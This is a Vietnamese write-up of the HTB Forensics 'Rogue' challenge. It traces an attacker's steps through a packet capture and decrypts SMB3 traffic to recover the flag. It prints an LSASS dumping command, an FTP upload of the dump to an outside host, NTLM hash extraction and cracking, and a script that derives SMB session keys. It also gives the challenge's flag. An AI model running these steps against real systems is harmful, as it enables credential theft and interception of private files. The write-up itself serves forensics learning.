---
title: "Rogue"
description: "SecCorp has reached us about a recent cyber security incident. They are confident that a malicious entity has managed to access a shared folder that stores..."
pubDate: 2026-05-27
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Medium"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Medium"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một file pcapng tên `capture.pcapng`
* **Description:** SecCorp liên hệ với chúng tôi về một sự cố an ninh mạng gần đây. Họ chắc chắn một đối tượng độc hại đã truy cập được vào một thư mục dùng chung lưu trữ các file mật. Threat intel của chúng tôi phát hiện một diễn đàn dark web nơi các nhân viên bất mãn rao bán quyền truy cập vào mạng nội bộ công ty để lấy tiền thưởng. Trên diễn đàn này, một nhân viên của SecCorp rao bán quyền truy cập của một user domain quyền thấp với giá 10K bằng tiền mã hóa. Nhiệm vụ của chúng ta là tìm ra cách chúng có được quyền truy cập vào thư mục đó và những bí mật công ty nào đã bị đánh cắp.
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
Với file pcapng được cho, kiểm tra `Protocol Hierarchy` mình thấy phần lớn gói tin truyền qua TCP, nên mình tập trung hoàn toàn vào giao thức này.

Ở TCP stream 0, mình thấy lịch sử PowerShell của máy:

![](/images/posts/rogue/pic1.png)

Lịch sử PowerShell này cho thấy attacker có một interactive shell trên WS02 dưới tài khoản local `ws02\rpaker`. Đầu tiên attacker kiểm tra user hiện tại và hostname:

```ps1
whoami  -> ws02\rpaker
hostname -> ws02
```

Sau đó chúng kiểm tra nhóm `Administrators` cục bộ và xác nhận `rpaker` có quyền local administrator. Điều này cho phép chúng truy cập và dump tiến trình `lsass.exe`.

Lệnh chính sử dụng `rundll32.exe` cùng `comsvcs.dll` để tạo full minidump của `LSASS`:

```ps1
rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump (Get-Process lsass).id C:\windows\temp\3858793632.pmd full
```

* **LSASS:** viết tắt của Local Security Authority Subsystem Service. Đây là tiến trình cốt lõi của Windows chịu trách nhiệm thực thi chính sách bảo mật cục bộ, xử lý đăng nhập, xác thực credential và quản lý các bí mật liên quan tới xác thực như:
  * NTLM hashes
  * Kerberos tickets
  * DPAPI master keys
  * Cached logon credentials

Bản dump được lưu tại `C:\windows\temp\3858793632.pmd`, sau đó nén thành `C:\windows\temp\3858793632.zip`. Tiếp theo attacker upload file nén này lên một FTP server bên ngoài:
`ftp://ftpuser:SZC0aBomFG@windowsliveupdater.com/3858793632.zip`

Cuối cùng, attacker xóa cả file dump lẫn file zip trong `C:\Windows\Temp` để dọn dẹp dấu vết trên máy.

Ở TCP stream 4, ta thấy kênh điều khiển FTP cho thấy attacker đang upload file LSASS dump đã nén lên FTP server bên ngoài:

![](/images/posts/rogue/pic2.png)

Ở stream kế tiếp là bản LSASS dump, nên mình extract file zip ra để phân tích tiếp. Giải nén xong thu được `3858793632.pmd`.

Để phân tích LSASS dump, Linux có một công cụ rất mạnh là `pypykatz` dùng để trích xuất credential trong LSASS dump:

```bash
python3 -m pypykatz lsa minidump 3858793632.pmd
```

![](/images/posts/rogue/pic3.png)

Sau khi lọc lại, có một số credential đáng chú ý:
```bash
CORP\rpaker
NTLM: a9fdfa038c4b75ebc76dc855dd74f0da
SHA1: 9400ae28448e1364174dde269b2cce1bca9d7ee8

CORP\athomson
NTLM: 88d84bad705f61fcdea0d771301c3a7d
SHA1: 60570041018a9e38fbee99a3e1f7bc18712018ba

CORP\WS02$
NTLM: d22d6b1d22e752ede3fcc8a4f19f0996
```

Có NTLM hash rồi, mình hy vọng tìm được flag bằng cách dùng hashcat crack mật khẩu của các user này. **Note:** Ta cần có sẵn wordlist trước để crack hash. Cá nhân mình dùng `rockyou.txt`, có thể tải [tại đây](https://github.com/brannondorsey/naive-hashcat/releases). Mình lưu hai NTLM hash của `rpaker` và `athomson` vào `hashes.txt` rồi chạy:

```bash
hashcat -m 1000 hashes.txt ~/wordlists/rockyou.txt
```

![](/images/posts/rogue/pic4.png)

Tuy nhiên mình chỉ crack được mật khẩu của `rpaker`, không có gì mới mẻ cả:

```text
rpaker:password123
```

Mình bị kẹt ở đây một lúc rồi quyết định quay lại file pcapng tìm thêm manh mối.

Sau vài phút tìm kiếm manh mối mới, mình thấy một giao thức đáng ngờ là `SMB2`, truyền khá nhiều gói `SMB3` đã mã hóa:

* **SMB2:** `Server Message Block version 2` là giao thức chia sẻ file của Windows dùng để truy cập file, thư mục, máy in, named pipe và các tài nguyên mạng khác qua mạng.

![](/images/posts/rogue/pic5.png)

Sau khi tìm hiểu, mình thấy bài viết này hướng dẫn rất chi tiết cách decrypt traffic SMB3: [Decrypting SMB3 Traffic with just a PCAP? Absolutely (maybe.)](https://medium.com/maverislabs/decrypting-smb3-traffic-with-just-a-pcap-absolutely-maybe-712ed23ff6a2)

Lý do cách này hoạt động bắt nguồn từ đặc tả giao thức của Microsoft. Trong [MS-NLMP 3.3.2 NTLM v2 Authentication](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nlmp/5e550938-91d4-459f-b67d-75d70009e3f3), Microsoft định nghĩa quá trình dẫn xuất khóa NTLMv2. Các phần quan trọng gồm:

```text
ResponseKeyNT = NTOWFv2(password, user, domain)
NTProofStr = HMAC_MD5(ResponseKeyNT, ServerChallenge || temp)
SessionBaseKey = HMAC_MD5(ResponseKeyNT, NTProofStr)
```

Trong file pcap, quá trình xác thực NTLMSSP để lộ `NTProofStr` và encrypted session key. Vì mình đã có NTLM hash của `athomson` từ LSASS dump, mình có thể tái hiện quá trình dẫn xuất khóa NTLMv2 và giải mã encrypted session key để lấy lại Random Session Key thực sự.

Tài liệu [MS-SMB2 1.7 Versioning and Capability Negotiation](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-smb2/fac3655a-7eb5-4337-b0ab-244bbcd014e8) của Microsoft giải thích rằng SMB 3.x hỗ trợ mã hóa có xác thực bằng AES. Microsoft cũng định nghĩa trạng thái theo từng phiên SMB2/SMB3 trong [MS-SMB2 3.2.1.3 Per Session](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-smb2/8174c219-2224-4009-b96a-06d84eccb3ae), bao gồm `Session.SessionId`, `Session.SessionKey`, `Session.EncryptionKey` và `Session.DecryptionKey`. Đây là lý do Wireshark/tshark có thể decrypt traffic SMB3 khi ta cung cấp đúng SMB Session ID và session key.

Tóm lại, ta có thể decrypt các gói SMB3 bằng những nguyên liệu sau:
* Username
* Workgroup
* NTLM hash/Password
* NTProofStr
* Encrypted session key
* SMB Session ID

Với `Username` và `Workgroup`, mình xác định được là `athomson` và `CORP`:

![](/images/posts/rogue/pic6.png)

Mình cũng tìm thấy `NTProofStr` và encrypted session key trong file pcapng:

![](/images/posts/rogue/pic7.png)

Các giá trị dùng để tính toán là:

```text
Username: athomson
Domain: CORP
NTLM hash: 88d84bad705f61fcdea0d771301c3a7d
NTProofStr: d047ccdffaeafb22f222e15e719a34d4
Encrypted Session Key: 032c9ca4f6908be613b240062936e2d2
SMB Session ID: 1500000000a00000
```

Để tính Random Session Key, mình dùng script Python sau:

```python
import hashlib
import hmac
import argparse

try:
    from Cryptodome.Cipher import ARC4
except Exception:
    print("Warning: You need pycryptodomex")

def decrypt_encrypted_session_key(key_exchange_key, encrypted_session_key):
    cipher = ARC4.new(key_exchange_key)
    return cipher.decrypt(encrypted_session_key)

parser = argparse.ArgumentParser(description="Calculate the SMB Random Session Key from NTLMSSP data.")
parser.add_argument("-u", "--user", required=True)
parser.add_argument("-d", "--domain", required=True)
parser.add_argument("-n", "--ntlmhash", required=True)
parser.add_argument("-p", "--ntproofstr", required=True)
parser.add_argument("-k", "--key", required=True)
args = parser.parse_args()

user = args.user.upper().encode("utf-16le")
domain = args.domain.upper().encode("utf-16le")
ntlm_hash = bytes.fromhex(args.ntlmhash)
ntproofstr = bytes.fromhex(args.ntproofstr)
encrypted_session_key = bytes.fromhex(args.key)

response_nt_key = hmac.new(ntlm_hash, user + domain, hashlib.md5).digest()
key_exchange_key = hmac.new(response_nt_key, ntproofstr, hashlib.md5).digest()
random_session_key = decrypt_encrypted_session_key(key_exchange_key, encrypted_session_key)

print(random_session_key.hex())
```

Mình chạy lệnh:

```bash
python3 SMB_decrypt.py -u athomson -d CORP -n 88d84bad705f61fcdea0d771301c3a7d -p d047ccdffaeafb22f222e15e719a34d4 -k 032c9ca4f6908be613b240062936e2d2 
```

![](/images/posts/rogue/pic8.png)

Script trả về random session key là: `9ae0af5c19ba0de2ddbe70881d4263ac`

Có SMB Session ID và Random Session Key vừa khôi phục được, mình dùng `tshark` để decrypt traffic SMB và export các file đã truyền:

```bash
mkdir files
tshark -r capture.pcapng \
  "-ouat:smb2_seskey_list:1500000000a00000,9ae0af5c19ba0de2ddbe70881d4263ac,"'"",""' \
  --export-objects smb,files
```

Lệnh này export ra file:

```text
%5ccustomer_information.pdf
```

Mở file PDF ra thấy flag nằm ở trang 3:

![](/images/posts/rogue/pic9.png)

### 3. Solution
1. **Kết quả:** Flag là `HTB{n0th1ng_c4n_st4y_un3ncrypt3d_f0r3v3r}`
